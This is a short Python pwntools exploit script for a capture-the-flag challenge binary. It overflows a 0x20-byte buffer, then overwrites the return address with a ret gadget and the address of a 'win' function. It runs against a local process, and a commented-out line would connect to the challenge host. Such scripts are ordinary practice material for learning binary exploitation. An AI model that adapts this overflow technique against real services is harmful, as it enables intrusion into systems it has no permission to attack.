#!/usr/bin/env python3

from pwn import *

BINARY = './dist/chall'
HOST = 'chall.agrihack.my.id'
PORT = 31877

elf = context.binary = ELF(BINARY)

# p = connect(HOST, PORT)
p = process(BINARY)

ret = 0x40101a
win = 0x4011a6

payload = flat(
    b'A'*0x20,
    ret,
    win
)

p.sendline(payload)

p.interactive()
